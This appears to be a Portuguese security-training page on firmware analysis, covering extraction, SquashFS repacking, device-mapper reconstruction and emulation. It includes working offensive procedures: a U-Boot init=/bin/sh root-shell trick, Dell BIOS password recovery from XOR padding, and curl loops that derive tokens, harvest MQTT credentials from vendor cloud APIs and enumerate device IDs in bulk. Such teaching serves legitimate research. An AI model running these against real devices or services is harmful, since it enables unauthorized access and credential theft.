# <span class="translation-source-anchor" id="firmware-analysis"></span>Análise de firmware

{{#include ../../banners/hacktricks-training.md}}

Para a etapa de descriptografia do firmware em uma cadeia de acesso ao serviço DDS/RTPS, consulte [o pivô composto do Unitree UPK](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Introdução**

### <span class="translation-source-anchor" id="related-resources"></span>Recursos relacionados

Para obter firmware por meio de interfaces de hardware expostas, consulte [Extração de firmware com auxílio do console UART](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) e [Extração de memória flash SPI](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Para realizar uma captura UART reproduzível durante a inicialização, antes do acesso ao console, consulte [Alimentação controlada por SCPI e aquisição com osciloscópio](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

O firmware é um software essencial que permite que os dispositivos funcionem corretamente, gerenciando e facilitando a comunicação entre os componentes de hardware e o software com o qual os usuários interagem. Ele fica armazenado em memória permanente, garantindo que o dispositivo possa acessar instruções essenciais desde o momento em que é ligado, o que leva à inicialização do sistema operacional. Examinar e, possivelmente, modificar o firmware é uma etapa crucial para identificar vulnerabilidades de segurança.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Coleta de informações**

**A coleta de informações** é uma etapa inicial crucial para entender a composição de um dispositivo e as tecnologias que ele utiliza. Esse processo envolve coletar dados sobre:

- A arquitetura da CPU e o sistema operacional que ela executa
- Detalhes do carregador de inicialização
- Layout de hardware e fichas técnicas
- Métricas da base de código e locais do código-fonte
- Bibliotecas externas e tipos de licença
- Histórico de atualizações e certificações regulatórias
- Diagramas de arquitetura e fluxo
- Avaliações de segurança e vulnerabilidades identificadas

Para isso, as ferramentas de **inteligência de código aberto (OSINT)** são inestimáveis, assim como a análise de quaisquer componentes de software de código aberto disponíveis, por meio de processos de revisão manual e automatizada. Ferramentas como [Coverity Scan](https://scan.coverity.com) e [LGTM, da Semmle](https://lgtm.com/#explore) oferecem análise estática gratuita que pode ser usada para encontrar possíveis problemas.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Obtenção do firmware**

A obtenção do firmware pode ser feita de várias maneiras, cada uma com seu próprio nível de complexidade:

- **Diretamente** da fonte (desenvolvedores, fabricantes)
- **Compilando-o** a partir das instruções fornecidas
- **Baixando** de sites oficiais de suporte
- Usando consultas de **Google dork** para encontrar arquivos de firmware hospedados
- Acessando diretamente o **armazenamento em nuvem** , com ferramentas como [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Interceptando **atualizações** por meio de técnicas man-in-the-middle
- **Extraindo** do dispositivo por conexões como **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) ou **PICit**
- **Monitorando** solicitações de atualização na comunicação do dispositivo
- Identificando e usando **pontos de acesso a atualizações codificados diretamente**
- **Despejando** a partir do bootloader ou da rede
- **Removendo e lendo** o chip de armazenamento, quando todo o resto falhar, usando ferramentas de hardware adequadas

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Logs apenas de UART: force um shell root por meio do ambiente do U-Boot na flash

Se a recepção UART RX for ignorada (somente logs), ainda é possível forçar um shell init **editando offline o blob do ambiente U-Boot** :<sup>[[6]](#references)</sup>

1. Despeje o conteúdo da flash SPI com um clipe SOIC-8 e um programador (3,3 V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Localize a partição do ambiente U-Boot, edite `bootargs` para incluir `init=/bin/sh` e **recalcule o CRC32 do ambiente U-Boot** para o blob.
3. Regrave apenas a partição do ambiente e reinicie; um shell deverá aparecer na UART.

Isso é útil em dispositivos embarcados nos quais o shell do bootloader está desativado, mas a partição do ambiente pode ser gravada por meio do acesso externo à flash.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Divulgação de código protegido por meio de uma tarefa de cópia do Firewall

Alguns MCUs permitem que o código de aplicação não protegido chame um gateway de região protegida, em vez de ler diretamente a Flash protegida. Após obter a execução de código da aplicação, inspecione cada tarefa do gateway como uma primitiva separada de transferência de memória. No caso do Cypherock X1, a porta de chamada do Firewall do STM32L4 aceitava uma tarefa, um ponteiro externo para `data`, um comprimento e um `address` protegido. Uma tarefa de gravação não rejeitou um ponteiro de origem de `data` que apontava para o código do Firewall. O chamador não podia ler esse código diretamente, mas o próprio gateway podia copiá-lo para um armazenamento não volátil protegido, que uma tarefa de leitura permitida expunha.<sup>[[15]](#references)</sup>

Para reproduzir esse tipo de divulgação, identifique uma página de armazenamento protegido gravável com uma tarefa de leitura correspondente, defina a origem da gravação para endereços sucessivos do código protegido e leia os bytes armazenados temporariamente. Verifique o meio de armazenamento antes de repetir as gravações: neste caso, era Flash, portanto era necessário apagar uma página antes de reutilizá-la. Os pesquisadores usaram uma rotina que apagava e restaurava o conteúdo válido do Secure Data Storage e, em seguida, armazenava temporariamente o código no espaço livre restante, em vez de sobrescrever os dados da carteira. Isso requer a execução de código no MCU e um ponto de entrada de chamada acessível; não é um bypass de leitura direta a partir de um host não autenticado.<sup>[[15]](#references)</sup>

O código recuperado pode revelar [lacunas de confiança nas atualizações de firmware e na integridade da inicialização](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Analisando o firmware

Agora que você **tem o firmware**, precisa extrair informações sobre ele para saber como tratá-lo. Algumas ferramentas que você pode usar:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Se não encontrar muita coisa com essas ferramentas, verifique a **entropia** da imagem com `binwalk -E <bin>`; se a entropia for baixa, é provável que ela não esteja criptografada. Se a entropia for alta, é provável que esteja criptografada (ou comprimida de alguma forma).

Além disso, você pode usar estas ferramentas para extrair **arquivos incorporados ao firmware**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Ou use [**binvis.io**](https://binvis.io/#/) ([código](https://code.google.com/archive/p/binvis/)) para inspecionar o arquivo.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Recursos gráficos brutos no flash externo

Um despejo SPI externo não é necessariamente o firmware executável do MCU. Para um alvo Cortex-M, compare o início de cada região de código candidata com o mapa de memória do dispositivo: uma tabela de vetores normal começa com um ponteiro de pilha SRAM plausível e um endereço do manipulador de reinicialização em memória executável. A ausência de uma tabela de vetores no deslocamento zero, por si só, não prova que o chip inteiro não contém código; inspecione outros deslocamentos e a organização da inicialização. Se `binwalk` não encontrar nenhum contêiner, inspecione os bytes brutos e correlacione os endereços de leitura do flash de uma [captura SPI decodificada](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) com as ações que carregam novas telas.<sup>[[14]](#references)</sup>

Para uma região de recursos gráficos de tela, experimente formatos de pixel e dimensões candidatos em vez de presumir que se trata de PNG/JPEG. O dispositivo citado usava quadros **80×160 RGB565 little-endian** : com dois bytes por pixel, um quadro tem **25.600 bytes** (25 KiB), não 24 quilobits. Um endereço de leitura do flash decodificado identificou o deslocamento do recurso gráfico da tela; o pesquisador converteu uma imagem preparada com `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, substituiu no despejo original o recurso gráfico de mesmo tamanho, gravou-o com `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` e confirmou a nova imagem na tela. Isso demonstra que *os recursos gráficos externos da tela* podem ser gravados; não demonstra a extração nem a regravação do firmware interno do MCU. Guarde o despejo original e verifique as dimensões, a ordem dos bytes, o deslocamento e o tamanho do conteúdo substituto antes de qualquer gravação.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Análise diferencial do flash e armazenamento de segredos XOR recuperáveis

Quando uma configuração de firmware não tem um formato de armazenamento documentado, primeiro faça várias leituras correspondentes do flash, altere **exatamente uma** configuração, despeje novamente o chip completo e compare os deslocamentos. Repetir o experimento com valores controlados permite distinguir a configuração de contadores e metadados de gravação; alterações em novos deslocamentos, em vez de no mesmo local, indicam um armazenamento somente de acréscimo ou estruturado como log. Mantenha as entradas excluídas/marcadas como removidas, pois os bytes de seus dados podem continuar recuperáveis.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Depois de localizar a região, extraia os módulos do firmware com ferramentas como `binwalk` e faça engenharia reversa do código que grava/valida os dados no Ghidra. Confirme no código os limites dos campos, o preenchimento, a indexação das chaves e a derivação das chaves, em vez de inferir o esquema apenas pelos padrões do texto cifrado.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Recuperação de chaves a partir de preenchimento com zeros criptografado

Conforme descrito em [Criptografia baseada em XOR](../../crypto/symmetric/#xor-based-encryption), o texto claro conhecido revela bytes do fluxo de chaves nos mesmos deslocamentos. Um campo de tamanho fixo fica especialmente exposto quando o preenchimento com zeros abrange todos os índices de uma chave XOR repetida: o preenchimento criptografado revela esses bytes da chave diretamente, pois `0x00 XOR key_byte = key_byte`. Se todos os índices da chave forem cobertos, reconstrua a chave a partir do trecho final do texto cifrado e descriptografe os bytes preenchidos.<sup>[[12]](#references)</sup>

O formato de senha do BIOS DVAR vulnerável da Dell é um exemplo concreto: o byte `0` de um campo de 32 bytes está em texto claro, enquanto os bytes `1..31` usam uma chave repetida de 20 bytes.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Para um comprimento de senha `L`, as posições `L..31` eram zero antes do XOR. Quando `L <= 12`, essas posições cobrem todos os índices da chave, permitindo recuperar a chave completa e a senha sem força bruta:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Recupere chaves de registros históricos

Não analise cada registro de forma independente. A chave DVAR é derivada aproximadamente como `modified_md5(device_seed || variable_GUID || password[0])`: a semente do dispositivo e o GUID são fixos, e a única entrada dependente da senha é o primeiro byte em claro. Isso resulta em, no máximo, 256 chaves por dispositivo, e faz com que registros iniciados pelo mesmo byte compartilhem uma chave. Agrupe os registros ativos e excluídos por esse byte; um registro histórico curto pode vazar a chave completa por meio do preenchimento e descriptografar um registro atual mais longo cujo próprio preenchimento seja insuficiente. Assim, a rotação de senhas pode aumentar a exposição quando o texto cifrado antigo é marcado como excluído, em vez de ser apagado.<sup>[[12]](#references)</sup>

A ferramenta [`dellpwn`](https://github.com/R3n5k1/dellpwn) localiza o DVAR, valida registros candidatos, recupera senhas e pode exibir os bytes brutos armazenados/da chave. Compile-a a partir de um checkout e examine uma imagem flash verificada da seguinte forma:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Para analisadores personalizados, rejeite falsos positivos usando a estrutura dos registros, restrições de caracteres imprimíveis, verificações do preenchimento com zeros, entropia da chave e consistência nos pontos em que a chave se repete. Se despejos repetidos mostrarem inversões esparsas de bits a cada gravação, enumere as máscaras observadas e classifique as correções com essas restrições, mas indique os caracteres ambíguos em vez de apresentar resultados heurísticos como recuperação exata.<sup>[[12]](#references)</sup>

Verificadores de senha devem armazenar um hash unidirecional com salt e iterado, em vez de texto cifrado reversível, e sistemas de armazenamento estruturados em log devem remover com segurança o material secreto substituído.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Obtendo o sistema de arquivos

Com as ferramentas comentadas anteriormente, como `binwalk -ev <bin>`, você já deve ter conseguido **extrair o sistema de arquivos**.\
O Binwalk normalmente o extrai para uma **pasta com o nome do tipo de sistema de arquivos**, que geralmente é um dos seguintes: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Extração manual do sistema de arquivos

Às vezes, o binwalk **não terá os bytes mágicos do sistema de arquivos entre suas assinaturas**. Nesses casos, use o binwalk para **encontrar o deslocamento do sistema de arquivos e extrair o sistema de arquivos compactado** do binário e **extraia-o manualmente** de acordo com o tipo, seguindo as etapas abaixo.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Execute o seguinte **comando dd** para extrair o sistema de arquivos Squashfs.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Como alternativa, também é possível executar o seguinte comando.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Para squashfs (usado no exemplo acima)

`$ unsquashfs dir.squashfs`

Depois disso, os arquivos estarão no diretório "`squashfs-root`".

- Arquivos de arquivo CPIO

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Para sistemas de arquivos jffs2

`$ jefferson rootfsfile.jffs2`

- Para sistemas de arquivos UBIFS com memória flash NAND

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Reempacotando um rootfs SquashFS dentro de uma imagem flash bruta

Para modificar um sistema de arquivos raiz SquashFS em um despejo bruto de flash, obtenha o início e o tamanho da partição na tabela de partições do dispositivo e, em seguida, extraia apenas essa região. No despejo documentado do Contra Pocket Player de 128 MiB, o rootfs começa no LBA 32768 e ocupa 133120 setores de 512 bytes (65 MiB). Reconstrua-o com a compressão gzip original e o tamanho de bloco de 131072 bytes. Verifique se o resultado cabe na partição antes de gravá-lo em uma cópia do despejo completo. A gravação final via RockUSB depende do dispositivo; este fluxo de trabalho não contorna as verificações de assinatura de firmware em outros dispositivos.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Use um sistema de arquivos que diferencie maiúsculas de minúsculas para a extração e o reempacotamento. Este rootfs contém links simbólicos para `libMali.so` e `libmali.so`. Em um volume do macOS que não diferencia maiúsculas de minúsculas, `unsquashfs` não consegue criar ambos; a ausência de um dos links pode impedir o RetroArch de iniciar após a regravação. Verifique se os dois links foram preservados após a extração, antes de reconstruir a imagem.<sup>[[20]](#references)</sup>

Para entender a tabela de partições, consulte [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Para saber mais sobre a verificação de assinaturas, consulte [Integridade do firmware](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Reconstruindo sistemas de arquivos raiz incorporados divididos

Se um dump bruto de eMMC/SSD contiver um cabeçalho de sistema de arquivos válido, mas seus deslocamentos de metadados ultrapassarem os limites nominais da partição, não o classifique imediatamente como corrompido. O código de inicialização incorporado pode montar o dispositivo raiz real a partir de vários intervalos físicos com o Device Mapper, portanto, extrair uma única partição GPT produz apenas o primeiro segmento.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Faça a triagem da imagem completa da mídia

Primeiro, confirme que a aquisição terminou, que o tamanho está estável e que nenhum processo de gravação ainda mantém a imagem aberta. Se o nome do arquivo codificar um endereço inicial/final, compare esse intervalo com a quantidade real de bytes. Recupere a GPT em modo somente leitura e anexe apenas o intervalo necessário; **não** execute `vgchange -ay` em um volume físico não confiável na estação de trabalho, pois podem ocorrer conflitos entre grupos de volumes e gravações não intencionais.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Prefira uma VM descartável quando a lógica de inicialização original ou uma pilha LVM precisar acessar a imagem completa. Registros históricos de inicialização de uma partição de inicialização padrão são especialmente úteis: o carregador de inicialização pode ter registrado deslocamentos de contêineres proprietários, comprimentos de componentes, seleção de slot, regras de alinhamento e verificação de assinatura. Use esses valores para extrair uma linha de comando/kernel/initramfs incorporados e, em seguida, valide cada saída individualmente com `file`, bytes mágicos e `binwalk`; a leitura até o fim do contêiner pode anexar acidentalmente um initrd, um objeto ACPI, ou uma assinatura ao kernel.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Recupere o mapa de blocos durante a inicialização

Extraia o initramfs do kernel e faça engenharia reversa de seu `/init` e de quaisquer bibliotecas de armazenamento. Em [Ferramentas de engenharia reversa e métodos básicos](../../reversing/reversing-tools-basic-methods/), siga as referências de strings para `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` e os caminhos das partições; em seguida, rastreie o código que seleciona o slot A/B ativo e constrói a tabela. Pontos de partida úteis no radare2 são `r2 -A init`, `afl`, `pdf @ main` e `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

O destino linear mapeia intervalos consecutivos de um dispositivo virtual para intervalos de um ou mais dispositivos de apoio. Uma tabela recuperada de dois segmentos costuma ter esta forma (todas as posições e comprimentos estão em setores de 512 bytes):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Reproduza exatamente os cálculos da linguagem de máquina, incluindo largura dos inteiros, deslocamentos de bits e conversões de unidades. Por exemplo, a expressão a seguir arredonda para baixo um tamanho em bytes até um limite de 4 KiB e só então o converte em setores de 512 bytes; substituí-la por `p4_bytes // 512` desloca o trecho final selecionado em `p4_bytes % 4096` sempre que a partição não estiver alinhada a páginas.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Reconstrua uma imagem plana para análise copiando os intervalos na ordem da tabela, em blocos limitados, em vez de carregar o dump completo da mídia na memória. Isso também evita criar dispositivos mapper no host. Mantenha os deslocamentos derivados da GPT, as contagens de setores invertidas e o comprimento da saída resultante como verificações separadas.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Diferencie corrupção de um erro constante de reconstrução

No SquashFS, verifique o valor mágico `hsqs` e decodifique o campo de 64 bits little-endian `bytes_used` no deslocamento 40 do superbloco antes de executar `unsquashfs`. Se a extração falhar em várias estruturas sem relação entre si, pesquise uma janela ampla em torno das posições esperadas e exija candidatos estruturais sólidos: um bloco de metadados descompactável, várias entradas de diretório válidas consecutivas, campos de inode plausíveis, um inode raiz compatível com a contagem de inodes ou uma estrutura válida de metadados de integridade. Uma única correspondência mágica não é suficiente.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Quando o mesmo delta com sinal torna válidas estruturas independentes — por exemplo, metadados de diretório e um registro verity —, a causa provável é um erro sistemático no início do segmento, e não bytes ausentes. Volte à aritmética invertida e procure restos descartados, problemas de sinal, estouro ou arredondamento de setores/páginas antes de tentar recuperar órfãos ou corrigir metadados do sistema de arquivos.<sup>[[9]](#references)</sup>

Por fim, mantenha separadas as fronteiras de proteção: volumes LUKS selados por TPM protegem a confidencialidade dos dados, enquanto um mapeamento dm-verity assinado protege a integridade do sistema de arquivos raiz. Um TPM de software não recupera uma chave selada ao TPM físico original, e inicializar um SquashFS modificado por meio de um init apenas para pesquisa que omite a verificação verity não forja sua assinatura nem rompe o dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Análise de firmware

Após obter o firmware, é essencial dissecá-lo para compreender sua estrutura e possíveis vulnerabilidades. Esse processo envolve o uso de várias ferramentas para analisar e extrair dados valiosos da imagem do firmware.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Ferramentas de análise inicial

Para ver mais ferramentas e materiais de leitura sobre análise de firmware, consulte a [seção de firmware de Ferramentas e recursos de terceiros](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

É fornecido um conjunto de comandos para a inspeção inicial do arquivo binário (referido como `<bin>`). Esses comandos ajudam a identificar tipos de arquivo, extrair strings, analisar dados binários e compreender os detalhes das partições e do sistema de arquivos:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Para avaliar o estado de criptografia da imagem, verifica-se a **entropia** com `binwalk -E <bin>`. Uma entropia baixa sugere ausência de criptografia, enquanto uma entropia alta indica possível criptografia ou compactação.

Para extrair **arquivos incorporados**, são recomendadas ferramentas e recursos como a documentação **file-data-carving-recovery-tools** e o **binvis.io** para inspeção de arquivos.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Extração do sistema de arquivos

Com `binwalk -ev <bin>`, geralmente é possível extrair o sistema de arquivos, muitas vezes para um diretório com o nome do tipo de sistema de arquivos (por exemplo, squashfs, ubifs). No entanto, quando o **binwalk** não reconhece o tipo de sistema de arquivos por causa da ausência de bytes mágicos, é necessário fazer a extração manualmente. Isso envolve usar `binwalk` para localizar o deslocamento do sistema de arquivos e, em seguida, o comando `dd` para extrair o sistema de arquivos:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Depois, dependendo do tipo de sistema de arquivos (por exemplo, squashfs, cpio, jffs2, ubifs), são usados comandos diferentes para extrair manualmente o conteúdo.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Análise do sistema de arquivos

Com o sistema de arquivos extraído, começa a busca por falhas de segurança. A atenção se volta para daemons de rede inseguros, credenciais embutidas no código, endpoints de API, funcionalidades do servidor de atualização, código não compilado, scripts de inicialização e binários compilados para análise offline.

Entre os **principais locais** e **itens** a inspecionar estão:

- **etc/shadow** e **etc/passwd** para obter credenciais de usuário
- Certificados e chaves SSL em **etc/ssl**
- Arquivos de configuração e scripts em busca de possíveis vulnerabilidades
- Binários incorporados para análise adicional
- Servidores Web e binários comuns de dispositivos IoT

Várias ferramentas ajudam a descobrir informações confidenciais e vulnerabilidades no sistema de arquivos:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) e [**Firmwalker**](https://github.com/craigz28/firmwalker) para buscar informações confidenciais
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) para análise abrangente de firmware
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), e [**EMBA**](https://github.com/e-m-b-a/emba) para análise estática e dinâmica

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Verificações de segurança em binários compilados

Tanto o código-fonte quanto os binários compilados encontrados no sistema de arquivos devem ser examinados em busca de vulnerabilidades. Ferramentas como **checksec.sh** para binários Unix e **PESecurity** para binários Windows ajudam a identificar binários desprotegidos que podem ser explorados.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Coleta de credenciais de configuração na nuvem e do MQTT por meio de tokens de URL derivados

Muitos hubs de IoT buscam a configuração de cada dispositivo em um endpoint na nuvem com um endereço semelhante a:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Durante a análise do firmware, você pode descobrir que `<token>` é derivado localmente do ID do dispositivo usando um segredo codificado, por exemplo:

- token = MD5( deviceId || STATIC_KEY ) e representado como hexadecimal em maiúsculas

Esse projeto permite que qualquer pessoa que descubra um deviceId e o STATIC_KEY reconstrua a URL e obtenha a configuração na nuvem, que frequentemente revela credenciais MQTT em texto simples e prefixos de tópicos.

Fluxo de trabalho prático:

1) Extraia o deviceId dos logs de inicialização da UART

- Conecte um adaptador UART de 3,3 V (TX/RX/GND) e capture os logs:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Procure linhas que exibam o padrão da URL de configuração na nuvem e o endereço do broker, por exemplo:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Recupere o STATIC_KEY e o algoritmo do token a partir do firmware

- Carregue os binários no Ghidra/radare2 e procure o caminho de configuração ("/pf/") ou o uso de MD5.
- Confirme o algoritmo (por exemplo, MD5(deviceId||STATIC_KEY)).
- Derive o token no Bash e converta o resumo para maiúsculas:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Colete a configuração na nuvem e as credenciais MQTT

- Monte a URL e obtenha o JSON com curl; analise-o com jq para extrair os segredos:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Explore o MQTT em texto simples e as ACLs fracas de tópicos (se houver)

- Use as credenciais recuperadas para se inscrever em tópicos de manutenção e procurar eventos sensíveis:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Enumerar IDs de dispositivos previsíveis (em grande escala e com autorização)

- Muitos ecossistemas incorporam bytes de OUI do fornecedor, produto e tipo, seguidos por um sufixo sequencial.
- É possível iterar IDs candidatos, derivar tokens e buscar configurações de forma programática:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Observações
- Sempre obtenha autorização explícita antes de tentar uma enumeração em massa.
- Sempre que possível, prefira a emulação ou a análise estática para recuperar segredos sem modificar o hardware de destino.


O processo de emulação de firmware permite fazer **análise dinâmica** do funcionamento de um dispositivo ou de um programa específico. Essa abordagem pode apresentar desafios relacionados a dependências de hardware ou arquitetura, mas transferir o sistema de arquivos raiz ou binários específicos para um dispositivo com arquitetura e ordem de bytes correspondentes, como um Raspberry Pi, ou para uma máquina virtual pré-compilada pode facilitar testes adicionais.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Emulação de binários individuais

Para examinar programas isolados, é fundamental identificar a ordem de bytes e a arquitetura de CPU do programa.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Exemplo com arquitetura MIPS

Para emular um binário com arquitetura MIPS, pode-se usar o comando:

```bash
file ./squashfs-root/bin/busybox
```

E para instalar as ferramentas de emulação necessárias:

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

Para MIPS (big-endian), usa-se `qemu-mips`; para binários little-endian, a opção é `qemu-mipsel`.

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>Emulação da arquitetura ARM

Para binários ARM, o processo é semelhante: o emulador `qemu-arm` é usado para a emulação.

### <span class="translation-source-anchor" id="full-system-emulation"></span>Emulação de sistema completo

